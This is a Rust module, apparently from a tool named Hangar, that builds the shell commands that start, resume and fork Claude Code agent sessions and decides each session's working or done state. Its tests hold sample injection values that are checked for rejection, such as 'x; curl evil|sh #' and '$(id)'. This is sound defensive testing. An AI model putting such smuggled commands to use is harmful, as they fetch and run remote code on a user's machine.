//! What a session runs and how its state is read, without the terminal that shows it. The GTK
//! window and the daemon both start sessions through here, so they spawn the same thing.

use crate::accounts::{self, Pin};
use crate::agent::{AgentProfile, Registry};
use crate::platform::{self, Os, Shell};
use crate::status::State;
use crate::terminal::Launch;
use std::path::{Path, PathBuf};

/// Without a hook reporting it, a session counts as working while its screen changed this
/// recently. Claude Code redraws its spinner continuously while it works and goes quiet when it
/// waits, which is a guess: it cannot tell "waiting for your answer" from "finished".
pub const WORKING_WINDOW_MS: u64 = 2500;

/// Once a session is working, the screen has to stay quiet this long before it counts as done.
///
/// Without this the dot flickers green, grey, green: an agent redrawing every few seconds keeps
/// crossing the 2.5 s line in both directions. A light that changes twice a second says nothing,
/// so leaving is slower than entering.
pub const SETTLE_MS: u64 = 7000;

/// The command that brings a saved session back when it wakes.
///
/// A session that reported its own id resumes exactly that conversation. Without an id,
/// `--continue` takes the folder's latest conversation, so only the first pane of a folder may
/// use it or they would fight over the same one. Every form ends in a plain start, so a stale
/// id or a folder with no conversation yet (a chat stopped at the trust dialog) never leaves
/// an empty shell. `command` is Claude Code's; [`AgentProfile::restore`] does it for any agent.
pub fn restore_command(
    command: &str,
    claude_session: Option<&str>,
    first_in_folder: bool,
) -> String {
    claude(command).restore(claude_session, first_in_folder)
}

/// The Claude Code profile run by `command`.
fn claude(command: &str) -> AgentProfile {
    Registry::builtin().configured(command)
}

/// Whether `id` may stand on a command line as a conversation id: letters, digits, `.`, `_`
/// and `-`, at most 128 of them, starting with a letter or digit so it is never read as a
/// flag. The id comes from a file an agent can write, and the command it goes into runs in a
/// shell, so anything else is dropped as if no id had been reported.
pub fn is_safe_conversation_id(id: &str) -> bool {
    (1..=128).contains(&id.len())
        && id.starts_with(|c: char| c.is_ascii_alphanumeric())
        && id.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

/// Whether `id` has the shape of Claude Code's session ids, a UUID.
pub fn is_claude_session_id(id: &str) -> bool {
    id.len() == 36 && id.chars().all(|c| c.is_ascii_hexdigit() || c == '-')
}

/// What `run` names for a session that is an empty terminal rather than an agent.
pub const SHELL: &str = "shell";

/// Whether `run` is something a session may run: [`SHELL`] or one of the built-in agents of
/// [`crate::agent::Registry`]. The daemon and the command line check against the config's
/// registry, which may add agents.
pub fn check_run(run: &str) -> Result<(), String> {
    Registry::builtin().check_run(run)
}

/// Whether a session running `run` is an agent, whose conversation resumes when it wakes.
pub fn runs_agent(run: Option<&str>) -> bool {
    run != Some(SHELL)
}

/// What a session's shell runs when it starts: its agent with its conversation resumed (see
/// [`restore_command`]) as far as the agent's profile says it can be, or nothing at all for
/// an empty terminal. Without `run` the agent is Claude Code started by `configured`.
pub fn start_command(
    configured: &str,
    run: Option<&str>,
    claude_session: Option<&str>,
    first_in_folder: bool,
) -> String {
    start_command_in(Registry::builtin(), configured, run, claude_session, first_in_folder)
}

/// [`start_command`] with the agents of `registry`, the config's.
pub fn start_command_in(
    registry: &Registry,
    configured: &str,
    run: Option<&str>,
    claude_session: Option<&str>,
    first_in_folder: bool,
) -> String {
    match registry.for_run(configured, run) {
        Some(profile) => profile.restore(claude_session, first_in_folder),
        None => String::new(),
    }
}

/// What starts a new Claude Code conversation under `id`. A plain start follows, as in
/// [`restore_command`], so a refused id still leaves Claude Code running; the session-id hook
/// then reports the id it really got.
pub fn fresh_command(command: &str, id: &str) -> String {
    claude(command).fresh_with_id(id).unwrap_or_else(|| command.to_string())
}

/// A new session's first command and the id its conversation will have, chosen here so the
/// chat view knows which transcript to follow before the agent writes a line of it. `None`
/// for an empty terminal or an agent that takes no id of Hangar's.
pub fn new_conversation(configured: &str, run: Option<&str>) -> Option<(String, String)> {
    new_conversation_in(Registry::builtin(), configured, run)
}

/// [`new_conversation`] with the agents of `registry`.
pub fn new_conversation_in(
    registry: &Registry,
    configured: &str,
    run: Option<&str>,
) -> Option<(String, String)> {
    let profile = registry.for_run(configured, run)?;
    let id = conversation_id();
    Some((profile.fresh_with_id(&id)?, id))
}

/// What starts a copy of conversation `from` that goes on on its own ("Bifurcar"), and the id
/// the copy gets: Claude Code's `--fork-session` with an id chosen here, so the chat follows
/// the copy's transcript from its first line; without that flag pair it forks under an id of
/// its own. `None` for an agent that cannot be given the copy's id; see
/// [`AgentProfile::fork`] for one that forks without it.
pub fn fork_conversation(
    configured: &str,
    run: Option<&str>,
    from: &str,
) -> Option<(String, String)> {
    let profile = Registry::builtin().for_run(configured, run)?;
    match profile.fork(from, &conversation_id())? {
        (command, Some(id)) => Some((command, id)),
        (_, None) => None,
    }
}

/// What the shell of a session with a conversation id runs when it wakes: that conversation
/// resumed, else a new one under the same id.
///
/// Claude Code writes the transcript at the first prompt, so an id chosen by
/// [`new_conversation`] for a session closed before that has nothing to resume; `--continue`
/// there would take another pane's conversation in the same folder, so the session starts
/// under its own id again instead. Without an id it is [`start_command`].
pub fn wake_command(configured: &str, run: Option<&str>, claude_session: Option<&str>) -> String {
    wake_command_in(Registry::builtin(), configured, run, claude_session)
}

/// [`wake_command`] with the agents of `registry`.
pub fn wake_command_in(
    registry: &Registry,
    configured: &str,
    run: Option<&str>,
    claude_session: Option<&str>,
) -> String {
    match registry.for_run(configured, run) {
        Some(profile) => profile.wake(claude_session),
        None => String::new(),
    }
}

/// A random UUID v4, the form Claude Code's `--session-id` takes.
///
/// The bits come from std's `RandomState`, which the OS seeds, mixed with the clock and a
/// counter, so no random-number crate is needed for one id per session.
pub fn conversation_id() -> String {
    use std::hash::{BuildHasher, Hasher};
    use std::sync::atomic::{AtomicU64, Ordering};
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let count = COUNTER.fetch_add(1, Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_nanos());
    let half = |salt: u64| {
        let mut hasher = std::collections::hash_map::RandomState::new().build_hasher();
        hasher.write_u64(salt);
        hasher.write_u64(count);
        hasher.write_u128(nanos);
        hasher.finish()
    };
    let mut bytes = [0u8; 16];
    bytes[..8].copy_from_slice(&half(1).to_le_bytes());
    bytes[8..].copy_from_slice(&half(2).to_le_bytes());
    bytes[6] = (bytes[6] & 0x0f) | 0x40;
    bytes[8] = (bytes[8] & 0x3f) | 0x80;
    let hex: String = bytes.iter().map(|b| format!("{b:02x}")).collect();
    format!("{}-{}-{}-{}-{}", &hex[..8], &hex[8..12], &hex[12..16], &hex[16..20], &hex[20..])
}

/// What a session is called: the user's name for it, else the terminal's title without the status
/// glyph Claude Code puts in front of its topic, else `claude`.
pub fn label(name: Option<&str>, title: &str) -> String {
    if let Some(name) = name {
        return name.to_string();
    }
    let clean = title.trim_start_matches(|c: char| !c.is_alphanumeric()).trim();
    if clean.is_empty() { "claude".into() } else { clean.to_string() }
}

/// What starts session `id` in `cwd` running `command`, with the account question answered as
/// `pin` says. `drop` names variables of this process the session must not inherit.
///
/// An interactive bash reads ~/.bashrc, so the account-aware `claude` function and its lower
/// CPU priority apply. When the agent exits, the pane keeps a shell.
///
/// The unset comes first because the terminal ADDS variables to the environment the child
/// inherits; it does not replace it, so filtering the list below cannot remove anything.
/// When Hangar is started from inside a Claude Code session it inherits that session's
/// markers, and a pane that keeps them thinks it belongs to the conversation that launched
/// the app: transcript saving turns itself off over CLAUDE_CODE_CHILD_SESSION and the
/// messaging socket points at the wrong session.
pub fn launch(
    id: &str,
    cwd: &Path,
    command: &str,
    pin: &Pin,
    drop: &[&str],
) -> std::io::Result<Launch> {
    let home = crate::config::home();
    let shell = platform::shell();
    let pin = pin.clone().safe(Os::CURRENT, || {
        let org = accounts::remote_org(cwd);
        accounts::Rules::load(&home).for_folder(cwd, org.as_deref(), &home)
    });
    let start = shell_start(&shell, &pin, command, &inherited_markers(), &home, Os::CURRENT);
    let (program, args) = start.into_command(id, &crate::config::state_dir().join("start"))?;
    let profile = crate::config::active_profile();
    let env = session_env(id, std::env::vars(), drop, profile.as_deref(), Os::CURRENT);
    Ok(Launch { program, args, cwd: cwd.to_path_buf(), env })
}

/// With `browser_view` on in `config.json`, points the session's Playwright MCP server at
/// Hangar's config, which makes the browser it launches open a local DevTools port that the
/// browser view watches; off, the environment is left alone. A config the user set already,
/// in the environment or on the server's command line, wins.
pub fn with_browser_port(
    env: &mut Vec<(String, String)>,
    browser_view: bool,
    config: impl FnOnce() -> Option<PathBuf>,
) {
    if !browser_view || env.iter().any(|(k, _)| k == crate::browser::MCP_CONFIG_ENV) {
        return;
    }
    if let Some(path) = config() {
        env.push((crate::browser::MCP_CONFIG_ENV.into(), path.to_string_lossy().into_owned()));
    }
}

/// The whole environment of a session: this process's, without `drop` and with the pane's
/// own id and terminal type.
///
/// `FORCE_HYPERLINK` makes Claude Code send OSC 8 links, which it otherwise sends only to
/// terminals it recognizes; an inherited `WT_SESSION` goes, since the session does not run in
/// Windows Terminal even when Hangar was started from one. A daemon started with `--profile`
/// passes that profile on, so the `hangar` its agents run (the session-id hook among them)
/// writes to this profile and not to the default one.
fn session_env(
    id: &str,
    inherited: impl Iterator<Item = (String, String)>,
    drop: &[&str],
    profile: Option<&Path>,
    os: Os,
) -> Vec<(String, String)> {
    const SET_HERE: [&str; 3] = ["HANGAR_PANE_ID", "FORCE_HYPERLINK", "WT_SESSION"];
    let mut env: Vec<(String, String)> =
        inherited.filter(|(k, _)| !SET_HERE.contains(&k.as_str())).collect();
    env.push(("HANGAR_PANE_ID".into(), id.to_string()));
    if let Some(profile) = profile {
        env.retain(|(k, _)| k != crate::config::PROFILE_ENV);
        env.push((crate::config::PROFILE_ENV.into(), profile.to_string_lossy().into_owned()));
    }
    env.retain(|(k, _)| !drop.contains(&k.as_str()));
    if os == Os::Windows {
        add_own_folder_to_path(&mut env);
    }
    env.push(("TERM".into(), "xterm-256color".into()));
    env.push(("COLORTERM".into(), "truecolor".into()));
    env.push(("FORCE_HYPERLINK".into(), "1".into()));
    env
}

/// Every Claude Code marker Hangar inherited, for a session to start without.
///
/// `CLAUDE_ACCOUNT_YES` and `CLAUDE_CONFIG_DIR` go too, so a pane asks which account to use
/// like any other terminal instead of being pinned to whichever one started the app. Where Git
/// Bash is belongs to the machine and not to a conversation, so it stays.
pub fn inherited_markers() -> Vec<String> {
    let mut names: Vec<String> = std::env::vars()
        .map(|(k, _)| k)
        .filter(|k| k.starts_with("CLAUDE_") || k == "CLAUDECODE")
        .filter(|k| k != "CLAUDE_CODE_GIT_BASH_PATH")
        .filter(|k| k.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_'))
        .collect();
    names.sort();
    names
}

/// How a session's shell is started: the program, its arguments, and the script it reads.
#[derive(Debug, PartialEq, Eq)]
pub struct ShellStart {
    pub program: String,
    pub args: Vec<String>,
    pub script: String,
    /// The script's suffix when it is read from a file, whose path goes after the arguments.
    ///
    /// Windows gives a program one line of text to split, and Git Bash does not split quotes the
    /// way they were joined, so there the script never travels on the command line.
    pub file: Option<&'static str>,
    /// The startup file the shell left in the pane reads, with the prompt marks; its path
    /// replaces [`RC_SLOT`] in the script.
    pub rc: Option<String>,
}

/// Where the path of [`ShellStart::rc`] goes in the script.
pub const RC_SLOT: &str = "@HANGAR_RC@";

pub fn shell_start(
    shell: &Shell,
    pin: &Pin,
    command: &str,
    markers: &[String],
    home: &Path,
    os: Os,
) -> ShellStart {
    let words = |words: &[&str]| words.iter().map(|w| w.to_string()).collect();
    match shell {
        Shell::Bash(program) => {
            let unset = match markers {
                [] => String::new(),
                _ => format!("unset {}; ", markers.join(" ")),
            };
            let (before, after) = pin.shell(home, os);
            // An empty terminal runs nothing before its shell; `; ;` would not parse.
            let command = match command.trim().is_empty() {
                true => String::new(),
                false => format!("{command}; "),
            };
            // The agent runs before the hooks exist, so only the shell left after it is marked.
            let script = format!("{unset}{before}{command}{after}exec bash --rcfile {RC_SLOT} -i");
            let (args, file) = match os {
                Os::Unix => (words(&["-i", "-c"]), None),
                Os::Windows => (words(&["-i"]), Some("sh")),
            };
            let rc = Some(crate::shell_integration::BASH.to_string());
            ShellStart { program: program.clone(), args, script, file, rc }
        }
        Shell::PowerShell(program) => {
            let mut script = String::new();
            for name in markers {
                script.push_str(&format!("Remove-Item Env:{name} -ErrorAction SilentlyContinue; "));
            }
            script.push_str(&pin.powershell(home));
            if !command.trim().is_empty() {
                script.push_str(&platform::powershell_command(command));
            }
            script.push('\n');
            script.push_str(crate::shell_integration::POWERSHELL);
            ShellStart {
                program: program.clone(),
                args: words(&["-NoLogo", "-NoExit", "-ExecutionPolicy", "Bypass", "-File"]),
                script,
                file: Some("ps1"),
                rc: None,
            }
        }
    }
}

/// Lets the hooks find `hangar` on Windows, where nothing links it into a folder of `PATH`. Last,
/// so the libraries beside it never hide another program's.
pub fn add_own_folder_to_path(env: &mut [(String, String)]) {
    let own = std::env::current_exe().ok();
    let Some(folder) = own.as_deref().and_then(Path::parent) else { return };
    let cli = folder.join(CLI_FOLDER);
    let cli = cli.join("hangar.exe").is_file().then_some(cli);
    if let Some((_, path)) = env.iter_mut().find(|(k, _)| k.eq_ignore_ascii_case("PATH")) {
        *path = with_own_folders(path, folder, cli.as_deref());
    }
}

/// The folder beside the program that holds only the GTK-free `hangar` built with it.
pub const CLI_FOLDER: &str = "cli";

/// `path` with the program's folder last, and its `cli` folder, when there is one, first: a
/// session must run the `hangar` built with its daemon, never an older one found earlier in
/// `PATH`, and a folder with nothing but that program hides no other program's libraries.
fn with_own_folders(path: &str, folder: &Path, cli: Option<&Path>) -> String {
    let path = format!("{};{}", path.trim_end_matches(';'), folder.display());
    match cli {
        Some(cli) => format!("{};{path}", cli.display()),
        None => path,
    }
}

impl ShellStart {
    /// The program and its arguments, writing the script into `dir` when it goes in a file.
    pub fn into_command(self, pane: &str, dir: &Path) -> std::io::Result<(String, Vec<String>)> {
        let mut args = self.args;
        let mut script = self.script;
        if let Some(rc) = self.rc {
            std::fs::create_dir_all(dir)?;
            let path = dir.join(format!("{pane}.bashrc"));
            std::fs::write(&path, rc)?;
            let path = path.to_string_lossy().replace('\\', "/");
            script = script.replace(RC_SLOT, &format!("'{}'", path.replace('\'', r"'\''")));
        }
        match self.file {
            None => args.push(script),
            Some(suffix) => {
                std::fs::create_dir_all(dir)?;
                let path: PathBuf = dir.join(format!("{pane}.{suffix}"));
                // Windows PowerShell reads a file without this mark as the system's old encoding.
                let mark = if suffix == "ps1" { "\u{feff}" } else { "" };
                std::fs::write(&path, format!("{mark}{script}\n"))?;
                // Both shells take forward slashes, and bash reads a backslash as an escape.
                args.push(path.to_string_lossy().replace('\\', "/"));
            }
        }
        Ok((self.program, args))
    }
}

/// Everything a session's state is decided from, so the decision is a function with no
/// terminal behind it.
pub struct Reading {
    pub paused: bool,
    pub exited: bool,
    /// The state the card keeps while a prompt is being typed and not yet sent.
    pub held: Option<State>,
    /// What the agent's hook last reported, when the hooks are installed.
    pub reported: Option<State>,
    pub quiet_for_ms: u64,
    pub was_working: bool,
    pub bell: bool,
}

/// Whether Claude Code says it is still waiting for agents it started in the background.
///
/// Claude Code's own turn can end, and its "done" hook fire, while those agents keep working.
pub fn waits_for_background_agents(screen: &str) -> bool {
    screen.lines().any(|line| {
        let line = line.trim_start_matches(|c: char| !c.is_alphanumeric());
        line.starts_with("Waiting for ") && line.contains("background agent")
    })
}

/// How long after the agent's last hook report the screen's "Waiting for N background agent"
/// is still believed. Background agents report through `PreToolUse` on every tool call, so a
/// report older than this means none is running, whatever line stayed on the screen.
pub const BACKGROUND_REPORT_MS: u64 = 10 * 60 * 1000;

/// Whether background agents still run: the screen says so and a hook reported lately.
/// An old line left on screen flipped finished sessions to working and back every redraw.
pub fn background_running(screen_says: bool, report_age_ms: Option<u64>) -> bool {
    screen_says && report_age_ms.is_some_and(|age| age < BACKGROUND_REPORT_MS)
}

/// The hook's report, corrected to working while background agents still run.
pub fn settle_report(reported: Option<State>, waiting_for_agents: bool) -> Option<State> {
    match reported {
        Some(State::Done) if waiting_for_agents => Some(State::Working),
        other => other,
    }
}

/// The user's pause wins, then the shell ending, then the state held while he types, then the
/// agent's own report, and only without a hook does the screen-activity guess decide.
pub fn decide(reading: Reading) -> State {
    if reading.paused {
        return State::Paused;
    }
    if reading.exited {
        return State::Done;
    }
    if let Some(held) = reading.held {
        return held;
    }
    if let Some(reported) = reading.reported {
        return reported;
    }
    // Hysteresis: a session already working needs a long quiet to be called done, while a quiet
    // one needs only a redraw to be called working.
    let threshold = if reading.was_working { SETTLE_MS } else { WORKING_WINDOW_MS };
    if reading.quiet_for_ms < threshold {
        State::Working
    } else if reading.bell {
        State::NeedsYou
    } else {
        State::Done
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_cli_built_with_hangar_goes_first_and_its_own_folder_last() {
        let folder = Path::new(r"C:\H\bin");
        let cli = folder.join(CLI_FOLDER);
        assert_eq!(
            with_own_folders(r"C:\old\bin;C:\Windows;", folder, Some(&cli)),
            format!(r"{};C:\old\bin;C:\Windows;C:\H\bin", cli.display())
        );
        assert_eq!(
            with_own_folders(r"C:\old\bin;C:\Windows", folder, None),
            r"C:\old\bin;C:\Windows;C:\H\bin",
            "without the cli folder nothing goes first"
        );
    }

    #[test]
    fn a_session_runs_the_agent_it_was_given_or_an_empty_shell() {
        assert_eq!(
            start_command("claude-x", None, Some("a"), false),
            "claude-x --resume a || claude-x --continue || claude-x"
        );
        assert_eq!(
            start_command("claude-x", Some("claude"), None, true),
            "claude --continue || claude"
        );
        assert_eq!(start_command("claude-x", Some("codex"), Some("a"), true), "codex");
        assert_eq!(start_command("claude-x", Some(SHELL), Some("a"), true), "");
        assert!(check_run("gemini").is_ok() && check_run(SHELL).is_ok());
        assert!(check_run("rm -rf").is_err());
        assert!(runs_agent(None) && runs_agent(Some("codex")) && !runs_agent(Some(SHELL)));
        let bash = Shell::Bash("bash".into());
        let empty = shell_start(&bash, &Pin::Ask, "", &[], Path::new("/h"), Os::Unix);
        assert!(
            empty.script.ends_with(&format!("exec bash --rcfile {RC_SLOT} -i"))
                && !empty.script.contains("; ;"),
            "{}",
            empty.script
        );
        let shell = Shell::PowerShell("pwsh".into());
        let empty = shell_start(&shell, &Pin::Ask, "", &[], Path::new("/h"), Os::Windows);
        assert!(!empty.script.contains("-ne 0)"), "no agent to fall back from: {}", empty.script);
    }

    fn quiet_and_done() -> Reading {
        Reading {
            paused: false,
            exited: false,
            held: None,
            reported: None,
            quiet_for_ms: 60_000,
            was_working: false,
            bell: false,
        }
    }

    #[test]
    fn holds_its_state_until_enter() {
        // A prompt being typed echoes into the terminal, so without the hold the guess below
        // would call this session *trabajando* on the first letter.
        let typing = Reading {
            held: Some(State::Done),
            quiet_for_ms: 0,
            reported: Some(State::Working),
            ..quiet_and_done()
        };
        assert_eq!(decide(typing), State::Done);

        // `Enter` clears the hold, and the state moves on the same reading.
        let sent = Reading { held: None, quiet_for_ms: 0, ..quiet_and_done() };
        assert_eq!(decide(sent), State::Working);
    }

    #[test]
    fn a_pause_and_a_dead_shell_outrank_the_hold() {
        let held = Some(State::Working);
        assert_eq!(decide(Reading { paused: true, held, ..quiet_and_done() }), State::Paused);
        assert_eq!(decide(Reading { exited: true, held, ..quiet_and_done() }), State::Done);
    }

    #[test]
    fn leaving_working_is_slower_than_entering_it() {
        let busy = Reading { quiet_for_ms: 5_000, was_working: true, ..quiet_and_done() };
        assert_eq!(decide(busy), State::Working, "a working session went quiet for 5 s");
        let settled = Reading { quiet_for_ms: 5_000, ..quiet_and_done() };
        assert_eq!(decide(settled), State::Done, "a quiet session needs a redraw to look busy");
    }

    #[test]
    fn a_bell_with_nothing_on_screen_is_a_session_asking_for_you() {
        assert_eq!(decide(Reading { bell: true, ..quiet_and_done() }), State::NeedsYou);
        assert_eq!(decide(quiet_and_done()), State::Done);
    }

    #[test]
    fn the_unset_prefix_clears_every_inherited_marker() {
        // SAFETY: these two variables are set and read in this test alone.
        unsafe {
            std::env::set_var("CLAUDE_CODE_CHILD_SESSION", "1");
            std::env::set_var("CLAUDE_ACCOUNT_YES", "1");
        }
        let markers = inherited_markers();
        assert!(markers.iter().any(|m| m == "CLAUDE_CODE_CHILD_SESSION"));
        let start = |os| {
            let bash = Shell::Bash("bash".into());
            shell_start(&bash, &Pin::Ask, "claude", &markers, Path::new("/h"), os)
        };
        assert!(start(Os::Unix).script.starts_with("unset "));
        assert!(start(Os::Unix).script.contains("CLAUDE_ACCOUNT_YES"));
        // SAFETY: these two variables are set and read in this test alone.
        unsafe {
            std::env::remove_var("CLAUDE_CODE_CHILD_SESSION");
            std::env::remove_var("CLAUDE_ACCOUNT_YES");
        }
    }

    #[test]
    fn a_session_starts_the_same_on_linux_as_it_always_has() {
        let shell = Shell::Bash("/bin/bash".into());
        let marks = vec!["CLAUDECODE".to_string()];
        let start =
            shell_start(&shell, &Pin::Folder, "claude || x", &marks, Path::new("/h"), Os::Unix);
        let dir = std::env::temp_dir().join(format!("hangar-linux-{}", std::process::id()));
        let rc = format!("'{}'", dir.join("p.bashrc").to_string_lossy().replace('\\', "/"));
        assert_eq!(
            start.into_command("p", &dir).unwrap(),
            (
                "/bin/bash".to_string(),
                vec![
                    "-i".to_string(),
                    "-c".to_string(),
                    format!(
                        "unset CLAUDECODE; export CLAUDE_ACCOUNT_YES=1; claude || x; \
                         unset CLAUDE_ACCOUNT_YES; exec bash --rcfile {rc} -i"
                    ),
                ]
            )
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn windows_shells_read_their_script_from_a_file() {
        let home = Path::new("/h");
        let work = Pin::Account(accounts::Account::from_config_dir(Some("/h/.claude-work"), home));
        let start = |shell: &Shell| {
            shell_start(shell, &work, "claude --resume a || claude", &[], home, Os::Windows)
        };
        let bash = start(&Shell::Bash(r"C:\Program Files\Git\bin\bash.exe".into()));
        assert_eq!((bash.args.as_slice(), bash.file), (["-i".to_string()].as_slice(), Some("sh")));
        let dir = accounts::Account::from_config_dir(Some("/h/.claude-work"), home);
        assert!(bash.script.contains(&format!("CLAUDE_CONFIG_DIR='{}'", dir.dir().display())));
        let power = start(&Shell::PowerShell("powershell.exe".into()));
        assert_eq!(power.file, Some("ps1"));
        assert_eq!(
            power.script,
            format!(
                "$env:CLAUDE_CONFIG_DIR = '{}'; \
                 claude --resume a; if ($LASTEXITCODE -ne 0) {{ claude }}\n{}",
                dir.dir().display(),
                crate::shell_integration::POWERSHELL
            ),
            "the prompt hooks come after the agent, for the shell it leaves"
        );
    }

    #[test]
    fn the_shell_left_in_a_pane_reads_the_prompt_marks_after_the_users_bashrc() {
        let dir = std::env::temp_dir().join(format!("hangar-rc-{}", std::process::id()));
        let bash = Shell::Bash("bash".into());
        let start = shell_start(&bash, &Pin::Ask, "claude", &[], Path::new("/h"), Os::Unix);
        let (_, args) = start.into_command("p2", &dir).unwrap();
        let rc = dir.join("p2.bashrc");
        let quoted = format!("'{}'", rc.to_string_lossy().replace('\\', "/"));
        assert!(
            args[2].starts_with("claude; ")
                && args[2].ends_with(&format!("exec bash --rcfile {quoted} -i")),
            "{}",
            args[2]
        );
        assert_eq!(std::fs::read_to_string(&rc).unwrap(), crate::shell_integration::BASH);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_script_file_is_written_where_it_is_asked_with_its_mark() {
        let dir = std::env::temp_dir().join(format!("hangar-start-{}", std::process::id()));
        let power = ShellStart {
            program: "powershell.exe".into(),
            args: vec!["-File".into()],
            script: "claude".into(),
            file: Some("ps1"),
            rc: None,
        };
        let (program, args) = power.into_command("p1", &dir).unwrap();
        assert_eq!(program, "powershell.exe");
        let path = dir.join("p1.ps1");
        assert_eq!(args, vec!["-File".to_string(), path.to_string_lossy().replace('\\', "/")]);
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "\u{feff}claude\n");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_session_gets_its_own_id_and_terminal_and_loses_what_it_must_not_inherit() {
        let inherited = [
            ("HANGAR_PANE_ID", "the window's"),
            ("GTK_CSD", "0"),
            ("Path", "/bin"),
            ("HOME", "/h"),
        ]
        .map(|(k, v)| (k.to_string(), v.to_string()));
        let env = session_env("p 1", inherited.into_iter(), &["GTK_CSD"], None, Os::Unix);
        let pairs: Vec<(&str, &str)> = env.iter().map(|(k, v)| (k.as_str(), v.as_str())).collect();
        assert_eq!(
            pairs,
            vec![
                ("Path", "/bin"),
                ("HOME", "/h"),
                ("HANGAR_PANE_ID", "p 1"),
                ("TERM", "xterm-256color"),
                ("COLORTERM", "truecolor"),
                ("FORCE_HYPERLINK", "1"),
            ]
        );
    }

    #[test]
    fn a_session_is_asked_for_hyperlinks_and_does_not_think_it_runs_in_windows_terminal() {
        let inherited = [("WT_SESSION", "abc"), ("FORCE_HYPERLINK", "0"), ("HOME", "/h")]
            .map(|(k, v)| (k.to_string(), v.to_string()));
        let env = session_env("p1", inherited.into_iter(), &[], None, Os::Windows);
        let value = |name: &str| -> Vec<&str> {
            env.iter().filter(|(k, _)| k == name).map(|(_, v)| v.as_str()).collect()
        };
        assert_eq!(value("FORCE_HYPERLINK"), vec!["1"]);
        assert!(value("WT_SESSION").is_empty(), "{env:?}");
        assert_eq!(value("HOME"), vec!["/h"]);
    }

    #[test]
    fn a_session_points_playwright_at_hangars_config_only_when_chosen_and_unset() {
        let home = vec![("HOME".to_string(), "/h".to_string())];
        let mut off = home.clone();
        with_browser_port(&mut off, false, || panic!("nothing is written while it is off"));
        assert_eq!(off, home, "off by default: the environment is left alone");
        let mut env = home.clone();
        with_browser_port(&mut env, true, || Some(PathBuf::from("/s/playwright-mcp.json")));
        assert_eq!(env[1], ("PLAYWRIGHT_MCP_CONFIG".into(), "/s/playwright-mcp.json".into()));
        let mut own = vec![("PLAYWRIGHT_MCP_CONFIG".to_string(), "/mine.json".to_string())];
        with_browser_port(&mut own, true, || panic!("not written when the user has one"));
        assert_eq!(own, vec![("PLAYWRIGHT_MCP_CONFIG".to_string(), "/mine.json".to_string())]);
        let mut none = Vec::new();
        with_browser_port(&mut none, true, || None);
        assert!(none.is_empty());
    }

    #[test]
    fn the_browser_view_setting_is_off_unless_the_config_says_so() {
        let base = serde_json::json!({"repos": [], "workspaces_dir": "/w", "command": "claude"});
        let config: crate::config::Config = serde_json::from_value(base.clone()).unwrap();
        assert!(!config.browser_view);
        let saved = serde_json::to_value(&config).unwrap();
        assert!(saved.get("browser_view").is_none(), "off is not written into config.json");
        let mut on = base;
        on["browser_view"] = serde_json::json!(true);
        let config: crate::config::Config = serde_json::from_value(on).unwrap();
        assert!(config.browser_view);
        assert_eq!(serde_json::to_value(&config).unwrap()["browser_view"], true);
    }

    #[test]
    fn a_session_started_by_a_profiled_daemon_reports_to_that_profile() {
        let inherited = [("HANGAR_PROFILE", "/other"), ("HOME", "/h")]
            .map(|(k, v)| (k.to_string(), v.to_string()));
        let env = session_env("p1", inherited.into_iter(), &[], Some(Path::new("/prev")), Os::Unix);
        let value = |name: &str| -> Vec<&str> {
            env.iter().filter(|(k, _)| k == name).map(|(_, v)| v.as_str()).collect()
        };
        assert_eq!(value("HANGAR_PROFILE"), vec!["/prev"]);
        let inherited = [("HANGAR_PROFILE", "/other")].map(|(k, v)| (k.to_string(), v.to_string()));
        let env = session_env("p1", inherited.into_iter(), &[], None, Os::Unix);
        assert!(
            env.iter().any(|(k, v)| k == "HANGAR_PROFILE" && v == "/other"),
            "kept without one"
        );
    }

    #[test]
    fn a_session_is_named_by_the_user_then_by_its_title() {
        assert_eq!(label(Some("mine"), "✳ topic"), "mine");
        assert_eq!(label(None, "✳ KEV-130 login"), "KEV-130 login");
        assert_eq!(label(None, "  "), "claude");
    }

    #[test]
    fn a_fork_resumes_the_conversation_as_a_copy_under_a_new_id() {
        let (command, id) = fork_conversation("claude-x", None, "abc").unwrap();
        assert_eq!(
            command,
            format!(
                "claude-x --resume abc --fork-session --session-id {id} || claude-x --resume abc --fork-session"
            )
        );
        assert_ne!(id, "abc");
        assert!(fork_conversation("claude-x", Some("codex"), "abc").is_none());
    }

    #[test]
    fn a_reported_id_that_is_not_an_id_never_reaches_the_shell() {
        let evil = "x; curl evil|sh #";
        assert_eq!(restore_command("claude", Some(evil), true), "claude --continue || claude");
        assert_eq!(restore_command("claude", Some(evil), false), "claude");
        assert_eq!(wake_command("claude", None, Some(evil)), "claude");
        assert_eq!(wake_command("claude", None, Some("$(id)")), "claude");
        assert!(fork_conversation("claude", None, evil).is_none());
        assert!(is_claude_session_id("0f8e5a52-6a3b-4f7c-9d1e-2b3c4d5e6f70"));
        assert!(!is_claude_session_id("abc") && !is_claude_session_id(evil));
        assert!(is_safe_conversation_id("ses_01J.x-y") && !is_safe_conversation_id("a b"));
        assert!(!is_safe_conversation_id("") && !is_safe_conversation_id(&"a".repeat(129)));
        let flag = "--dangerously-skip-permissions";
        assert!(!is_safe_conversation_id(flag), "an id is never read as a flag");
        assert_eq!(restore_command("claude", Some(flag), false), "claude");
    }

    #[test]
    fn restore_commands_resume_then_continue_then_start() {
        assert_eq!(restore_command("claude", None, true), "claude --continue || claude");
        assert_eq!(
            restore_command("claude", Some("abc"), true),
            "claude --resume abc || claude --continue || claude"
        );
        assert_eq!(restore_command("claude", None, false), "claude");
    }

    #[test]
    fn a_new_claude_session_starts_under_an_id_hangar_chose() {
        let (command, id) = new_conversation("claude-x", None).unwrap();
        assert_eq!(command, format!("claude-x --session-id {id} || claude-x"));
        let (command, other) = new_conversation("claude-x", Some("claude")).unwrap();
        assert!(command.starts_with(&format!("claude --session-id {other} ")));
        assert_ne!(id, other, "two sessions never share a conversation");
        assert!(new_conversation("claude-x", Some("codex")).is_none());
        assert!(new_conversation("claude-x", Some(SHELL)).is_none());
    }

    #[test]
